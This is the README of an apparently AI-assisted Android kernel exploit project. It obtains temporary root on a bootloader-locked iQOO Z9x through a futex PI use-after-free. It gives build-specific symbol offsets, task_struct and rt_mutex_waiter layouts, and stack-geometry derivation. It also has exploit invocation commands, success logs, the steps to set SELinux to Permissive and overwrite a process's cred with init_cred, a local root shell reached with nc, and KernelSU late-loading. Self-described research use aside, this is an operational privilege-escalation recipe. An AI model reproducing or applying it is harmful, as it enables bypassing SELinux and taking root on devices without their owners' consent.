# iQOO Z9x (V2353A) 临时 Root 实录 — GhostLock (CVE-2026-43499)

> 一次针对锁定 Bootloader 的 vivo 机型、在**不刷机、不解 BL、不写系统分区**前提下
> 拿到临时 root 的完整技术记录。含漏洞确认、栈几何推导、写原语实现、踩坑清单。

---

## ⚠️ 免责声明

**请务必先读这一节。**

1. **本文档与全部代码由 AI（大语言模型）生成**，作者仅提供设备、测试与方向判断。
   AI 生成内容可能存在事实错误、推导漏洞或安全隐患，**请自行独立验证**，不要盲信。
2. **仅用于作者本人的个人设备**（一台自购的 iQOO Z9x / PD2353）。作者不对任何
   他人在自己设备上使用本项目的后果负责。
3. 本项目涉及**内核内存破坏类漏洞利用**，属于高风险操作。可能导致：
   - 设备内核 panic、自动重启；
   - 系统服务（zygote / system_server）崩溃循环，短时无法开机；
   - 极端情况下数据损坏、无法开机（本机型 BL 锁定，救砖手段有限）。
4. **仅限安全研究与个人学习**。请勿用于任何未经授权的设备、他人设备，或任何
   商业/攻击用途。使用者须自行确认其行为在所在地合法。
5. 本记录中的偏移、帧大小、符号地址**只对特定内核构建有效**（见「设备事实」）。
   换机型、换固件、换内核版本后**全部失效**，硬套会直接 panic。
6. 作者与 AI 均**不对使用本项目造成的任何直接或间接损失承担责任**。使用即表示
   你已理解并接受上述全部风险。

---

## 目录

- [一、这是什么](#一这是什么)
- [二、环境与设备事实](#二环境与设备事实)
- [三、漏洞确认](#三漏洞确认)
- [四、关键偏移速查](#四关键偏移速查)
- [五、栈几何：从猜窗口到实测](#五栈几何从猜窗口到实测)
- [六、W1：把 SELinux 写成 Permissive](#六w1把-selinux-写成-permissive)
- [七、W2：拿到 root shell](#七w2拿到-root-shell)
- [八、内核镜像获取与几何推导方法](#八内核镜像获取与几何推导方法)
- [九、KernelSU late-load（可选延伸）](#九kernelsu-late-load可选延伸)
- [十、late-load 断网根因与修复](#十late-load-断网根因与修复)
- [十一、手机端 Termux 提权](#十一手机端-termux-提权)
- [十二、踩坑清单](#十二踩坑清单)
- [十三、目录说明](#十三目录说明)

---

## 一、这是什么

iQOO Z9x（vivo，PD2353）Bootloader 锁定、verified boot green，无法刷入 Magisk /
KernelSU 做持久 root。但该机内核（5.10.246）存在 **GhostLock 漏洞
（CVE-2026-43499，futex PI 链 UAF）**，可以利用它：

1. **W1**：把一个 8 字节写入原语打到 `selinux_state.enforcing`，把 SELinux
   从 Enforcing 改成 Permissive；
2. **W2**：用同一套原语把子进程的 `cred` / `real_cred` 改成 `init_cred`，拿到
   完整 caps 的 root shell（只监听 `127.0.0.1:31337`）。

**全部是内存写，重启即恢复**，不改任何分区，不影响正常开机。属于「临时 root」，
不是持久化 root。

在此之上还可以（可选）用 `ksud late-load` 临时加载 KernelSU 内核模块，得到一个
「越狱模式」的 su（重启消失）。

---

## 二、环境与设备事实

| 项 | 值 |
|---|---|
| 型号 | V2353A / PD2353（国行） |
| 系统 | Android 14 / OriginOS 4 (14.1) |
| 固件 | PD2353_A_14.0.14.16.W10.V000L1 |
| 内核 | `5.10.246-gki-gf078fbf46bfa` |
| 内核编译 | 2026-07-15 |
| 安全补丁 | 2026-06-01 |
| SoC / GPU | SM6450 骁龙 6 Gen 1 / Adreno 710v1 |
| 内存 | MemTotal ≈ 7.24 GB |
| 页大小 / VA_BITS | 4 KB / 39（`CONFIG_ARM64_VA_BITS=39`，`CONFIG_VMAP_STACK=y`） |
| 引导 | locked、verified boot green |

**内核配置要点**（`/proc/config.gz` 导出）：

```
CONFIG_LTO_CLANG_FULL=y     ← 全 LTO：跨构建帧大小不能硬套
CONFIG_CFI_CLANG=y
CONFIG_KASAN_HW_TAGS=y
CONFIG_DEBUG_SPINLOCK=n
CONFIG_DEBUG_RT_MUTEXES=n
CONFIG_IP_SCTP 未开
CONFIG_USER_NS 未开
CONFIG_AF_RXRPC 未开
```

cmdline：`kasan=off page_poison=on console=null log_buf_len=3M
kernel.panic_on_rcu_stall=1 allow_mismatched_32bit_el0 ...`

两条关键影响：

- **`panic_on_rcu_stall=1`**：利用过程一旦把内核拖进 RCU stall，约 20–30 秒后
  自动 panic 重启。好处是「卡死探针」能自愈，坏处是每次卡死都要重启。
- **`console=null`**：panic 信息不上屏、`dmesg` 也拿不到（pstore 需 root）。
  但 vivo 自己的崩溃记录 `/data/bbkpanic/exp_*.txt` 是 **shell 可读**的，是本机
  唯一能拿到 panic 绝对地址的通道（见 §八）。

**信息通道现状**：`/proc/kallsyms`、`/proc/iomem`、`dmesg`、`kptr_restrict` 全部
Permission denied（SELinux）；**唯一可用的是 perf**（`perf_event_paranoid=-1`）。

`/proc/slabinfo` 实测（用来确认结构体大小）：

```
task_struct  5056
cred_jar     192
mm_struct    960      ← 不是 6.x 的 1280
```

---

## 三、漏洞确认

### GhostLock (CVE-2026-43499) — 存在 ✅

vivo 自己的 panic 记录 `/data/bbkpanic/exp_01.txt`：

```
PC is at rt_mutex_adjust_prio_chain+0x188/0x1948
Current Executing Process: [CPU, 1][poc64, 5717]
 rt_mutex_adjust_prio_chain → rt_mutex_adjust_pi → __sched_setscheduler → __do_sys_sched_setattr
```

`poc64` 是社区 PoC，说明该漏洞在本机构建上确实可触发。

**漏洞本质**：`CMP_REQUEUE_PI` 返回 EDEADLK 回滚时，`remove_waiter()` 清的是
`current->pi_blocked_on`（发起 requeue 的线程），而不是 waiter 线程的字段。于是
waiter 的 `pi_blocked_on` 仍指向 futex 栈帧里的 `rt_waiter`（记作 **A**）——一个
**悬垂指针**（「幽灵」）。后续任何让该任务参与 PI 链的操作（如 `sched_setattr`
改优先级）都会顺着 A 去读写已被释放/覆盖的栈内存，从而得到一个可控写原语。

### DirtyFrag — 不可用 ❌

```
# CONFIG_USER_NS is not set        ← 路径A 必需
# CONFIG_AF_RXRPC is not set       ← 路径B 必需
```

### Adreno GPU (CVE-2025-21479) — 存在但走不通 ⚠️

- `/dev/kgsl-3d0` 可访问，context 能创建，GPU 命令能提交
- GPU 页表覆写生效（触发 XPU/TZ 错误证明）
- **卡点：拿不到我们自己 buffer 的物理地址**
  - `/proc/self/pagemap` → PFN 被清零
  - `/proc/iomem` → Permission denied
  - `/sys/class/kgsl/kgsl-3d0/` → Permission denied
  - `kgsl_map` 返回的是 GPU 虚拟地址（IOMMU），不是物理地址

---

## 四、关键偏移速查

相对 `_text` = `0xffffffc008000000`（本机 `5.10.246-gki-gf078fbf46bfa` 专用）：

| 符号 | 偏移 | 备注 |
| --- | --- | --- |
| `selinux_state`（enforcing@0） | `0x2ED0318` | W1 写目标（`CONFIG_SECURITY_SELINUX_DISABLE` 未开 → enforcing 在偏移 0） |
| `init_cred` / `init_task` | `0x2B110F0` / `0x2AFC080` | W2 用 |
| `empty_zero_page` | `0x2D3D000` | 全局共享零页。**任何路径都不得写入**（见 §十二） |
| `__hyp_bss_start..end` | `0x2D3A000..0x2D3C000` | 运行期全零、可安全当 scratch：伪 task / fake lock 都从这里取（`GLK_ZL_OFF` 指这里） |
| `sysctl_bootid` | `0x2EEF78D` | 回读验证用 |
| `el0_sync`（+0x1b8） | `0x12700`（锚点 `0x128B8`） | **slide 锚点，跨构建不变** |
| `_stext` / `_etext` | `+0x10000` / `+0x1C40000` | 用来拟合 KASLR 基址 |

`task_struct` 字段（5.10，取自本机 `z9x.bin`）：

```
prio=0x84  normal_prio=0x8c  sched_task_group=0x310
pi_lock=0x86c  pi_waiters=0x880  pi_top_task=0x890  pi_blocked_on=0x898
pid=0x5c8  tgid=0x5cc  atomic_flags=0x590
real_cred=0x778  cred=0x780  comm=0x790  tasks=0x4c8  seccomp=0x848
```

`struct rt_mutex_waiter`（5.10 是紧凑布局，6.6 有 `wake_state` 把它推到 0x44）：

```c
struct rb_node  tree_entry;    // 0x00
struct rb_node  pi_tree_entry; // 0x18
struct task_struct *task;      // 0x30
struct rt_mutex *lock;         // 0x38
int  prio;                     // 0x40
u64  deadline;                 // 0x48
// 共 0x50 字节，无 ww_ctx（6.x 才有）
```

---

## 五、栈几何：从猜窗口到实测

幽灵的地址 **A** 落在某个 syscall 的内核栈帧里。要利用它，必须让另一个 syscall
的可控缓冲区 **B** 覆盖 A。这段几何是本项目最耗时的部分。

### 5.1 为什么不能照抄别人的 profile

网上现成的 GhostLock profile（Sony / Honor 等 5.10 设备）给的 `waiter_shift`
在本机全部不成立。原因是 **vivo 的内核构建和上游 GKI 有差异**：

- 设备 `__sched_setscheduler` 大小 `0x1680`，GKI 是 `0x1530`；
- `selinux_blob_sizes` / `security_hook_heads` 与 OTA ELF 差 `0x700`；
- 全 LTO 下内联决策随源码变动，帧大小不能跨构建硬套。

### 5.2 方法一：perf 采 SP 反推（有效）

`/proc/kallsyms` 被挡，但 perf 可用。`perf_ip.c` 用
`PERF_TYPE_HARDWARE + PERF_COUNT_HW_CPU_CYCLES + exclude_user=1 +
PERF_SAMPLE_REGS_INTR(SP) + CALLCHAIN` 采内核栈指针，再按「相对最浅 SP」做直方图
归簇，用调用链把每个簇映射到具体函数。

实测 futex 段簇：`S-0xe0, S-0x1a0, S-0x1b0, S-0x200, S-0x210, S-0x2c0, S-0x3e0`
（`S` = syscall 入口 SP）。

- `S-0xe0` / `S-0x1a0` 正好是 `__arm64_sys_futex`(0xe0) / `do_futex`(0xc0) 的帧底
  → 前两层与上游一致；
- `S-0x400` 簇的样本 IP 落在 `futex_wait_requeue_pi` 本体里
  → **`fwrp_sp = S-0x400`**，即设备 `futex_wait_requeue_pi` 帧 ≈ **0x260**
  （上游是 0x1b0，大了 0xb0）。

waiter 位置由 `add x27, sp, #0x20` / `str x27,[sp,#0x20]`（RB_CLEAR_NODE 自指针）
确认为 `fwrp_sp + 0x20`，于是：

> **A = S − 0x400 + 0x20 = S − 0x3E0**

### 5.3 方法二：ptrace 载体（最终采用）

`PTRACE_SETREGSET(NT_PRFPREG)` 的 `fpr_set` 帧里有一个 **0x210 字节**的
`struct user_fpsimd_state` 缓冲区：

```
stp x29,x30,[sp,#-0x40]!   ; 帧 0x40
sub sp, sp, #0x240          ; 再 0x240
add x0, sp, #0x20           ; struct user_fpsimd_state newstate
mov w2, #0x210              ; memset 0x210
```

整条链：`__arm64_sys_ptrace 0x10 + sys_ptrace 0x40 + arch_ptrace 0x10 +
ptrace_request 0x170 + ptrace_regset 0x40 + fpr_set 0x280`。按 OTA 反汇编推算
`ptrace_regset` 帧底在 `S-0x210`，得 `B = S-0x470`；而设备 perf 实测
`ptrace_regset` 帧底在 `S-0x290`（比 OTA 再深 0x80），所以设备上的实际窗口更深。
源码（`src/core/fops.c`）以 OTA 推算的 `B = S-0x470`、窗口
`[S-0x470, S-0x260)` 为准来放 waiter 偏移：

> **缓冲区 B = S − 0x470，窗口 `[S-0x470, S-0x260)`**；设备实测窗口再深 0x80，
> 两者都能盖住 `A`（本机实测 `A = S-0x3E0`，见 §5.2）。

实测 `PTRACE_SETREGSET(len=0x210)` 返回 0（拷贝发生在内容校验之前）。
**注意：plant 之后到触发之前不能有任何 syscall**，否则 waiter 的内核栈会被新
syscall 的帧覆盖，幽灵失效。

> **关于 A 的两个数值**：`S-0x3E0` 是**设备构建**（14.0.14.16 / `gf078fbf46bfa`）
> 的 perf 实测值；OTA 14.0.14.21 反汇编按上游 `fwrp` 帧 0x1b0 会算成
> `A = S-0x330`（`src/core/fops.c` 的注释即用此值做起点）。两者是**不同构建**
> 下的值，不是矛盾——vivo 的 `fwrp` 帧被撑到约 0x260，所以设备上 A 更深。

### 5.4 走过的弯路（为什么不用 select / MCAST / compat）

| 载体 | 缓冲区窗口 | 结果 |
| --- | --- | --- |
| native select（pselect6 nfds=320） | `[S-0x240, S-0x150)` | 够不到 A，且 select 深链会覆盖 A |
| native MCAST（`ip_setsockopt` 0x108） | `[S-0x390, S-0x288)` | 差 8 字节没盖到 A |
| IPv6 MCAST | `[S-0x3d8, S-0x2d0)` | 同样差一点 |
| compat MCAST（32 位 0x104） | `[S-0x288, S-0x184)` | 不命中 |
| tcp_zerocopy_receive | — | 5.10 结构只有 0x28 字节，无 msg_control，**不可用** |
| **ptrace NT_PRFPREG** | `[S-0x470, S-0x260)` | ✅ **命中** |

另一个重要教训：`select()` 阻塞会破坏幽灵（它的深调用帧
`core_sys_select → do_select → poll_schedule_timeout` 覆盖了 A 所在区域），
而 `nanosleep` 帧更浅、不会。所以「起幽灵」和「触发」之间的等待不能用 select。

---

## 六、W1：把 SELinux 写成 Permissive

### 6.1 多位置同铺：一个相位一次盖 7–8 个位置

假 waiter 只用到这几个字段：`+0x00 parent / +0x08 right / +0x10 left / +0x30 task /
+0x38 lock / +0x40 prio / +0x48 deadline`。取：

- `parent = prio = 零页 slot 地址 ZT`（两者必须相等）
- `right = deadline = 0`
- `left = 写目标`（`selinux_state`）
- `task = ZT`、`lock = 另一个零区 slot WZ`

这样 stride 0x40 的位置互不冲突：`w+0x40` 既是上一个的 prio 又是下一个的 parent
（都取 ZT），`w+0x48` 既是 deadline 又是下一个的 right（都取 0）。一个 0x210
缓冲区一次能铺 **7–8 个位置**（相位 0x00 时 8 个，其余 7 个），覆盖同一相位
（`k mod 0x40`）的全部 8 字节偏移。因为 `k` 必为 0x10 的倍数，**显式传 4 个相位**
（0x30/0x20/0x10/0x00）即可扫全；代码内部另留了 0x38…0x08 四个兜底相位。

### 6.2 关键细节：写入值必须保住 `initialized`

`selinux_state` 结构（5.10，`CONFIG_SECURITY_SELINUX_DISABLE` 未开）：

```c
struct selinux_state {
    bool enforcing;      // offset 0  ← 要写 0
    bool checkreqprot;   // offset 1
    bool initialized;    // offset 2  ← 必须保住 1
    bool policycap[8];   // offset 3-10
};
```

写入值 `base + 0x100` 的字节分布：byte0=0x00（enforcing=0 ✅）、byte1=0x01
（checkreqprot，无害）、**byte2 = base 的 bit16**。实测 24 次泄漏页基址 bit16
几乎全是 0 → `initialized` 被清 → SELinux 内部状态错乱 → 表现为「写入成功但没生效」。

修复：强制 `(base & ~0x10000) | 0x10000`，三项都正确。

### 6.3 复现命令

```sh
# 设备侧（先测 slide，见 §八）
# 注意 GLK_ZL_OFF 必须是 __hyp_bss 区（0x2d3a000），绝不能填 empty_zero_page
# （0x2d3d000）——后者是全局共享零页，写入会导致开机 zygote 崩溃循环。
# pd2353 已配 off_hyp_bss，也可以直接省略这个变量让它自动取。
GLK_SLIDE=0x... GLK_ZL_OFF=0x2d3a000 GLK_CARRIER=ptrace GLK_ZEROLOCK=1 \
GLK_MCAST=1 GLK_MCAST_SCAN=4 GLK_PHASE=0x30,0x20,0x10,0x00 GLK_SLOT_BASE=45 \
./glk_scan --write1
```

命中日志（格式示例，非本仓留存记录）：

```
w1 carrier check: ret=0 errno=0 child=...
w1 plant phase=0x30 positions=7 zt=... wz=...
w1 plant phase=0x30 setopt=0/0 chain=done enforce_off=1
W1 SUCCESS via multi-plant phase=0x30
```

设备侧验证：

```
$ cat /sys/fs/selinux/enforce
0
$ getenforce
Permissive
```

宿主机一键脚本：`python run_limited.py 5 python -I tools/run_w1w2.py 45 40 3`
（等启动 → 锚点测 slide → W1+W2）。

---

## 七、W2：拿到 root shell

### 7.1 思路

`GLK_MCAST_SCAN=5` = W1+W2 一条龙（**同一进程**，避免 W1 进程退出时 owner 线程
卡在 PI futex 上把内核拖进 RCU stall）：

1. W1（若 SELinux 还开着）→ 记住命中的相位 P；
2. `perf_event_open(PERF_TYPE_TRACEPOINT, kmem_cache_alloc{,node})` 挂在 waiter
   线程上；
3. fork 子进程（子进程轮询 `getuid()`，变 0 后写 `/data/local/tmp/w2_root.txt`
   并起一个只监听 `127.0.0.1:31337` 的 root shell 服务）；
4. 从 perf ring 里找 `bytes_req == 0x13c0` 的分配 → 子进程 `task_struct`；
5. 相位 P 多位置铺：`*(task+0x780)=init_cred`（cred）、`*(task+0x778)=init_cred`
   （real_cred）。父写副作用落在 `init_cred+8/+0x10`（gid/suid 被改，uid/euid 仍 0）。

**为什么用 perf tracepoint 泄漏 task_struct**：SELinux 关掉后 tracefs 可读。
`kmem_cache_alloc` 的 tracepoint 记录里有 `ptr` 和 `bytes_req`，而
`PERF_SAMPLE_RAW` 拷的是**原始二进制结构**，不经过 `kptr_restrict` 的 `%p` 过滤。
fork 的 `task_struct` 分配发生在父任务上下文、`bytes_req == 0x13c0`，所以对 pid=0
挂这两个 tracepoint、fork 一次就能直接拿到子进程 `task_struct` 地址。

### 7.2 成功日志（格式示例）

> 以下是作者设备上实测输出摘录，**格式示例**。本仓库 `evidence/` 里的日志来自更早
> 的构建，输出格式与当前版本不同，不能直接对照；能用本仓二进制复现的验证点在
> `evidence/ksu_lateload_success.txt`（late-load 后 `su -c id` → uid=0）。

```
mode5: W1 hit phase=0x30
mode5: child pid=19907 task=ffffff803ada93c0
mode5 phase=0x30 write[0]: target=ffffff803ada9b40 ... chain=done
mode5 phase=0x30 write[1]: target=ffffff803ada9b38 ... chain=done
W2 PROOF (phase=0x30): uid=0 euid=0 gid=987405112
W2 SUCCESS: child uid=0
```

### 7.3 root 入口

```bash
adb forward tcp:31337 tcp:31337
# 用任意 TCP 客户端连 127.0.0.1:31337
adb shell "nc 127.0.0.1 31337"
```

验证：

```
# cat /proc/self/status | grep -E "^Uid|^Gid"
Uid:	0	0	0	0
Gid:	987405112	987405112	987405112	987405112
# ls /data
SecureElement  adb  anr  apex  app
# cat /proc/1/cmdline
/system/bin/init second_stage
# getenforce
Permissive
```

`Uid` 四列全 0、`ls /data` 可列、能读 `/proc/1/cmdline` → root + init_cred 的
完整 caps。

**为什么用本地 socket 而不是 setuid / adb root**：

- `/data` 是 `nosuid`，setuid 方案不可行；
- `setprop service.adb.root` 被属性服务拒绝（init_cred 的 kernel SID 不在属性
  策略里）；
- 所以用**只监听 `127.0.0.1` 的 socket + `/system/bin/sh -i`** 交付 root shell。

**已知代价**：`Gid` 是大数，因为父写副作用把 `init_cred+8` 覆盖成了 `target`
的低 32 位。uid/euid/fsuid 不受影响，`ls /data`、读 `/proc/1` 都正常。

### 7.4 临时性

- SELinux 与 cred 都是内存里的写，**重启全部恢复**；
- root shell 服务进程是 exploit 的子进程，父进程退出后由 init 收养，能一直用到重启。

---

## 八、内核镜像获取与几何推导方法

这一节是方法论，换机型时最有参考价值。

### 8.1 拿 vivo OTA 全量包（不走付费固件站）

社区项目 `JerryTse-OSS/VIVO-OTA-Tracker` 的 Python 版完整实现了 vivo 升级协议
（AES-128-CBC + `jnisgmain_v2@com.bbk.updater` token，POST
`https://sysupgrade.vivo.com.cn/vgc/v2/getVgcAndPatch.do?`）。用设备参数查询：

```
-m <机型代号> -d <型号> -v <当前版本> -a <Android 版本> --isfull true
```

返回一个全量包直链（CDN 支持 Range 206，直连即可）。

### 8.2 只抽 boot.img：远程解析 payload.bin

纯 requests + stdlib + zstandard，不用下 6GB：

1. Range 读 zip 尾部 → EOCD/zip64 → 中央目录；`payload.bin` 是 **stored**
   （method=0），数据起点 = 本地头 + 30 + name_len + extra_len。
2. payload 头 **大端**：`CrAU` + version(u64) + manifest_size(u64) +
   meta_sig_size(u32)，随后是 manifest protobuf。
3. 清单字段号（AOSP `update_metadata.proto`）：
   `DeltaArchiveManifest.partitions=13`、`PartitionUpdate.partition_name=1`、
   `new_partition_info=7`、`operations=8`；`InstallOperation.type=1/
   data_offset=2/data_length=3/dst_extents=6/dst_length=7`。
4. **vivo 自定义 op type=14 = REPLACE_ZSTD**（数据头 `28 b5 2f fd`）；官方枚举只到 13。
5. 只 Range 取 boot 分区的几个 op 数据块，解压拼出 `boot.img`，再按 boot v4 头
   取出内核 Image。
6. 用 OTA 清单里的 `PartitionInfo.hash` 校验 boot.img，字节级可信。

### 8.3 转成带符号的 ELF

```
vmlinux-to-elf Image-246 vmlinux-246.elf   # base 0xffffffc008000000
```

然后反汇编 `futex_wait_requeue_pi` / `core_sys_select` / `ip_setsockopt` 量帧大小，
得到 A 与各载体 B 的差值。

### 8.4 用 panic 记录对账 slide（本机唯一可靠通道）

`/data/bbkpanic/exp_*.txt` 不只是函数名+偏移，还有**绝对 PC/LR 和完整 backtrace**：

```
PC is at [<ffffffe2415216d8>] rb_erase+0x7c/0x354
LR is at [<ffffffe240c236ec>] rt_mutex_adjust_pi+0x174/0x2fc
```

拿它和注入的 slide 对账：`el0_sync+0x1b8` 的运行时地址减 `0x128b8` 正好落在 2MB
对齐的 base 上（多个 boot、多个记录全部吻合）。这同时证明了两件事：

1. perf 测的 slide 是对的（改用 `el0_sync` 锚点统计后，每条采样调用链都落在
   同一个 2MB 对齐基址上——命中数/总数常为 900~1900 / 900~1900，即几乎全中，
   比 IP 区间拟合稳）；
2. 设备内核与 OTA 的函数**内部偏移**不同（同一 boot 内 `el0_sync` 偏移一致，但
   `rt_mutex_adjust_pi` +0xA38、`rb_erase` +0x1188），所以只有**帧大小/调用链**
   能跨构建参考，函数偏移不能。

### 8.5 测 slide 的锚点法

`perf_ip 1 0 0 1` 的 raw 采样里，几乎每条调用链都有 `el0_sync+0x1b8`（设备偏移
`0x128b8`，多个 panic 记录交叉验证过）。直接统计：

```
base = 出现次数最多的 (chain_addr - 0x128b8) & ~0x1FFFFF
```

比「用采样 IP 的 [min,max] 拟合」稳得多（后者会被中断路径带偏，可能差 2MB）。

---

## 九、KernelSU late-load（可选延伸）

在拿到临时 root 之后，可以进一步临时加载 KernelSU 内核模块，得到一个
「越狱模式」的 su。**重启即消失**，不写分区。

### 9.1 为什么能装（虽然持久化装不了）

持久化仍然装不了：BL 锁死不能刷 boot/init_boot，vivo 无内核源码，无法在开机时
加载。但 KernelSU 官方支持 **LKM 在临时 root 下 late-load**：`ksud` 从内嵌资产取
`{kmi}_kernelsu.ko`，用 kallsyms 手工重定位后加载，**绕开 vermagic/modversions
校验**。

### 9.2 KMI 必须手动指定

ksud 的 `parse_kmi_from_uname()` 要求 uname 里有 `androidNN`；本机是
`5.10.246-gki-...`，`/vendor/lib/modules` 的 vermagic 也没有 →
`ksud boot-info current-kmi` 直接报 `Failed to get KMI from boot/modules`。必须传：

```sh
--kmi android12-5.10
```

### 9.3 流程

```bash
# 1) 临时 root（若设备已重启）；新 boot 用 45/40，同 boot 重试换 35/30
python run_limited.py 5 python -I tools/run_w1w2.py 45 40 3

# 2) 下载/校验/安装/加载/验证 一键
KSU_DOWNLOAD_MIRROR=<镜像前缀> \
  python run_limited.py 5 python -I tools/ksu_lateload.py
```

设备侧等价命令：

```sh
# 安装管理器（必须在 late-load 之前，因为加载后 SELinux 会回 Enforcing）
pm install -r /data/local/tmp/KernelSU.apk

# 通过 127.0.0.1:31337 的临时 root shell 执行
/data/local/tmp/ksud late-load --allow-shell \
  --package-name me.weishu.kernelsu --kmi android12-5.10

# 验证
cat /proc/modules | grep kernelsu
su -c id
```

### 9.4 副作用

- `/proc/modules`：`kernelsu ... Live`
- `getenforce` → **Enforcing**（KernelSU 设计行为，加载后自动接管）
- `su -c id` → `uid=0 context=u:r:ksu:s0`
- 管理器显示「工作中 [越狱模式]」
- **late-load 后网络会全断**（见 §十），脚本会自动修
- 重启后全部消失

> 注意：本仓库**不包含** KernelSU 模块（去广告、hosts、Zygisk 等）的安装脚本。
> 那部分属于应用层改造，与「拿临时 root」无关，且各模块的风险/冲突需要单独评估
> （例如 Zygisk 系模块之间可能因各自打包的 inline hook 框架冲突导致应用卡启动）。

---

## 十、late-load 断网根因与修复

### 10.1 现象

- 手机连着 Wi-Fi，系统显示「无互联网连接」；
- 移动数据也不可用；
- 手机 ping 不到网关，网关也 ping 不到手机；
- **硬重启（清掉 root/KernelSU）后立刻恢复正常**。

### 10.2 定位

1. **只跑 W1+W2**（无 KernelSU）：网关/公网/DNS 全部 0% 丢包 → 漏洞本身无罪。
2. **加载 KernelSU**（模块全部 disable）：立刻 100% 丢包 → 问题在 KernelSU 层。
3. 对比 SELinux 策略能力位：

| 状态 | `network_peer_controls` | 网络 |
| --- | --- | --- |
| 只提权（stock 策略） | **0** | 正常 |
| KernelSU late-load 后 | **1** | 全断 |

4. 出问题那次开机的 dmesg 里是成片的：

```
avc: denied { send } for comm="Dns_127_10368" saddr=<手机IP>
  daddr=<网关> dest=53 netif=wlan0 scontext=u:r:netd:s0
  tcontext=u:object_r:unlabeled:s0 tclass=packet permissive=0
audit: audit_lost=259922 audit_rate_limit=5 audit_backlog_limit=64
```

`audit_lost` 涨到几十万（审计限流 5 条/秒），说明**所有出站包**都被拒。

### 10.3 机制

`network_peer_controls=1` 时，内核 `sock_has_perm()` 用 `sk_security->peer_sid`
（网络 socket 默认是 `unlabeled`）作为 `packet send` 的检查目标；该设备的 vivo
策略没有 `allow ... unlabeled packet send`，于是全部拒绝。stock 策略这个位是 0，
检查目标是 socket 自身标签（self），所以正常。

KernelSU late-load 加载 `kernelsu.ko` 时会读取并重载 SELinux 策略（补 su 规则），
重载后这个位被置 1 → 断网。**与任何模块无关**。

### 10.4 修复（优先保 Enforcing，失败退回 Permissive）

`ksud sepolicy apply` 可以往活动策略里补规则。**语法是 KernelSU 自己的格式：
类名独立成词、不加冒号**（写成 `unlabeled:packet` 会解析失败）。规则文件：

```
allow domain unlabeled packet { send recv };
```

执行：

```sh
su -c '/data/local/tmp/ksud sepolicy apply /data/local/tmp/netfix.rule'
getenforce                      # 仍是 Enforcing
ping -c 2 <你的网关>            # 0% 丢包
```

**注意：这条规则不是每次都生效。** 有的 boot 实测有效（Enforcing 下 0% 丢包、
Wi-Fi VALIDATED）；但另一些 boot 同样的规则（以及显式 `netif`/`node`/`packet`
规则、`permissive shell`）都没能恢复网络，且 logcat 里看不到对应 AVC（静默拒绝）。

因此脚本采用**探测 + 兜底**：应用规则后用默认网关 ICMP 探一次，探不通就
`setenforce 0` 退回 Permissive（网络立刻恢复，代价是 SELinux 不强制）。

### 10.5 注意

- 规则是**内存态**：冷重启后随 KernelSU 一起消失；每次 late-load 后都要补。
- 排查时：`dmesg` 里的 `tclass=packet` 会被审计限流（`audit_lost` 很大时可见条数
  远少于实际拒绝）；`logcat -b all -d | grep "avc: *denied"` 里的 `auditd` 行更完整。

---

## 十一、手机端 Termux 提权

目标：不连电脑，在手机上用 Termux + 无线调试自连 adb 完成同一套 W1+W2。

**实测可行的链路**：

1. 装 Termux（`termux/termux-app` 的 `github-debug_arm64-v8a.apk`，sha256 校验）；
2. `pkg` 源换成国内镜像，装 `python` / `android-tools`；**必须把 `libc++` 升到
   最新**，否则 `adb` 报 `cannot locate symbol _ZNSt6__ndk113__hash_memoryEPKvm`；
3. 把 PC 的 `~/.android/adbkey{,.pub}` 复制到 Termux 的 `~/.android/`（免授权弹窗）。
   **这是私钥，只在自己的设备之间搬**；更稳妥的做法是用「无线调试」重新配对生成
   一对新的 key，不要把这个私钥拷贝到任何不受控的地方；
4. adb 自连：PC 端 `adb tcpip 5555` 后 Termux 可直接 `adb connect 127.0.0.1:5555`；
   没有 PC 时用「无线调试」配对（`adb pair 127.0.0.1:<配对端口> <码>` →
   `adb connect 127.0.0.1:<调试端口>`），每次重启后端口都会变，需要重新配对；
5. 设备上会出现 `emulator-5554` 之类的条目，**所有 adb 命令必须
   `-s 127.0.0.1:<端口>`**，脚本把目标写进 `~/z9x/serial.txt`；
6. adb 需要 `TMPDIR`（Termux 交互式 shell 自带；用 `run-as` 跑时要显式给
   `/data/data/com.termux/files/usr/tmp`）。

脚本建议放在手机 `~/z9x/`：`pair.sh`（配对/连接 + 写 serial.txt）、
`z9x_root.py`（测 slide → W1+W2 自动换 slot → 可选 late-load → 网络修复）。
**这两个手机端脚本未包含在本仓库**（属于作者本机的私有封装），上面的链路描述
足够你按自己的习惯重写。

---

## 十二、踩坑清单

### 12.1 致命坑

| 坑 | 现象 | 解法 |
| --- | --- | --- |
| **写脏 `empty_zero_page`** | 开机后 zygote/zygote64 在 ART `LoadImage` 里 SIGSEGV 崩溃循环（画面停在 iQOO logo，随后被看门狗重启） | 伪 task **必须放 `__hyp_bss`**。零页是全局共享的，链的 parent 写会污染所有新匿名页。**纯内存污染，重启即恢复** |
| **slot 复用** | 下一轮 `rt_mutex_enqueue` 走进已释放栈指针 → hang | 每次运行换 `GLK_SLOT_BASE`（45→40→35…） |
| **plant 后还有 syscall** | 幽灵失效、链不生效 | plant 之后到触发之前不能有任何 syscall |
| **select 阻塞起幽灵** | 幽灵被深调用帧覆盖 | 用用户态空转或 nanosleep，不要用 select |

### 12.2 稳定性

- **幽灵搭建约一半 boot 会卡死**（futex 等待丢唤醒 / 链内 spin → RCU stall），
  失败就重跑；punch 后补了 `SIGUSR1`，但对「链内 spin」无效。
- **W1/W2 必须同一进程**（mode5），否则 W1 进程退出时 owner 线程卡在 PI futex 上
  会把内核拖进 RCU stall。
- **gid 被改坏**是写 cred 指针的已知代价，不影响 uid。
- 多次 panic 均自动恢复、不丢数据（`panic_on_rcu_stall=1` 自愈）。

### 12.3 设备操作坑

| 坑 | 现象 | 解法 |
| --- | --- | --- |
| `chmod 755` 丢失 | `can't execute: Permission denied` | push 后必须显式 chmod，并 `md5sum` 对比确认 |
| Git Bash 路径转换 | `adb push` 把 `/data/...` 转成 `C:/Program Files/Git/...` | 用 `MSYS_NO_PATHCONV=1` |
| heredoc 截断 | `adb shell 'cat > x << EOF'` 内容丢失 | 用编辑器生成文件再 push |
| panic 丢日志 | 文件大小对、内容全 NUL | 宿主侧每 3s `sync; cat` 轮询 |
| 内存碎片化 | 泄漏成功率 60%→6% | 重启手机恢复 |
| 子进程泄漏 | 1000+ 子进程卡顿 | 每轮 `ps -A \| grep -c gl_`，超 1100 说明泄漏没修好 |

---

## 十三、目录说明

```
.
├── README.md            本文档
├── BUILD.md             快速上手（构建 + 复现命令）
├── LICENSE.md           免责声明与 MIT 许可
├── .gitignore           忽略本机产物（内核镜像、dump、panic 原始文件等）
